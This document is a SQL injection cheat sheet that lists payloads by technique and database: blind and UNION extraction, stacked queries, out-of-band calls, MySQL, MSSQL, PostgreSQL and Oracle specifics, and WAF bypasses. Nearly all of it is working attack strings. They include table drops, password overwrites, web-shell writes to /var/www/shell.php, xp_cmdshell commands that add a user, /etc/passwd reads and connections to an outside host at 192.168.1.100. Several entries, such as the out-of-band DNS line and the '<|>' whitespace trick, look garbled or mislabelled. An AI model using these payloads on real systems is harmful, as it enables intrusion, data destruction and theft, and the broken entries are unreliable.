1. Basic Detection & Boolean-Based Blind



# Error-based (force errors)
' OR 1=1-- 
" OR 1=1--
') OR 1=1--
1' ORDER BY 1--
1' ORDER BY 999--

# Boolean blind (true/false responses)
' AND 1=1--
' AND 1=2--
' AND SUBSTRING(user(),1,1)='r'--
' AND ASCII(SUBSTRING(database(),1,1))>64--

# Time-based blind
' AND IF(1=1,SLEEP(5),0)--
' AND (SELECT * FROM (SELECT SLEEP(5))a)--
'; WAITFOR DELAY '0:0:5'--
2. Union-Based Exploitation



# Determine columns
' UNION SELECT 1,2,3--
' ORDER BY 1--
' ORDER BY 999-- (error = max columns)

# Database info
' UNION SELECT 1,database(),user()--
' UNION SELECT 1,@@version,schema_name FROM information_schema.schemata--

# MySQL tables/columns
' UNION SELECT 1,table_name,column_name FROM information_schema.columns--

# MSSQL
' UNION SELECT 1,name,0 FROM sysobjects--
' UNION SELECT 1,name,col.name FROM sysobjects,syscolumns WHERE sysobjects.id=syscolumns.id--

# PostgreSQL
' UNION SELECT 1,tablename,columnname FROM pg_tables t, pg_class c, pg_attribute a WHERE t.tablename=c.relname AND c.oid=a.attrelid--
3. Stacked Queries (MySQL/MSSQL/PostgreSQL)



'; DROP TABLE users;--
'; UPDATE users SET password='hacked' WHERE id=1;--
'; SELECT * INTO OUTFILE 'C:/shell.php'--
'; DECLARE @qry NVARCHAR(99);SET @qry='\\192.168.1.100\share\c.txt';EXEC master.dbo.xp_cmdshell @qry--
4. Advanced Payloads
Out-of-Band (DNS/HTTP)



# DNS
' AND (SELECT LOAD_FILE(0x3a302e302e302e30))--

# HTTP (MySQL)
' UNION SELECT 1,LOAD_FILE(CONCAT('\\\\',(@@datadir,'\\1.php')))-- 
Second-Order SQLi



# Register: '); DROP TABLE users; --
# Login trigger: '; EXEC sp_... --
Blind Extractors (1 char at a time)



# MySQL
AND ASCII(SUBSTRING((SELECT database()),1,1))>64
AND LENGTH((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1))=5

# MSSQL (bitwise)
AND 1=CAST((SELECT SUBSTRING(@@version,1,1)) AS int)

# PG
AND ord(substring((SELECT version()),1,1))>64
5. Database-Specific Payloads
MySQL



# Version info
' UNION SELECT @@version,@@hostname,user()--

# Load data
' UNION SELECT LOAD_FILE('/etc/passwd')--
' INTO OUTFILE '/var/www/shell.php'--

# Functions
HEX(),UNHEX(),CONCAT(),CHAR(),SLEEP(),BENCHMARK()
MSSQL



# XP Commands
'; EXEC xp_cmdshell 'net user hacker pass /add';--

# OpenRowset
'; DECLARE @x INT; SELECT @x=1; WHILE(@x>0) BEGIN SELECT * FROM OPENROWSET('SQLOLEDB','trusted_connection=yes;data source=tcp:192.168.1.100;','exec sp_who') AS T1; SELECT @x=@x-1 END; --

# Registry
'; EXEC xp_regwrite 'HKEY_LOCAL_MACHINE','SOFTWARE\foo','bar','REG_SZ','value';--
PostgreSQL



# Version/Users
' UNION SELECT version(),current_user--

# File read
' UNION SELECT pg_read_file('/etc/passwd',0,1000)--

# Commands
'; COPY (SELECT '<?php system($_GET["cmd"]); ?>') TO '/var/www/shell.php';--
Oracle



# Version
' UNION SELECT banner FROM v$version--

# File read
' UNION SELECT UTL_FILE.FREAD('/etc/passwd',1000) FROM dual--

# OS Command
' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS('10.0.0.1') FROM DUAL)=1--
6. Bypass Techniques
WAF Evasion



# Case variation
UnIoN SeLeCt
uNiOn/**/sElEcT

# Comments
' UNION/**/SELECT 1,2--
' UN/**/ION SELECT 1,2--
' UNION SEL/**/ECT 1,2--

# Encoding
' UNION SELECT CHAR(49),CHAR(50)--
' UNION SELECT 0x312c32--

# Whitespace
'<|>UNION<|>|SELECT<|>|1--
'/**/UNION/**/SELECT/**/1--

# Tail/Head
admin' UNION SELECT...
1 UNION SELECT... WHERE id=1
Filter Bypasses



# Double encoding
%27 OR 1=1--
%2527 OR 1=1--

# String concatenation
' OR ''='' OR ''
CONCAT('OR','1=1')

# Functions
(SELECT * FROM users WHERE id=1 AND 1=CAST((SELECT table_name FROM information_schema.tables) AS INT))
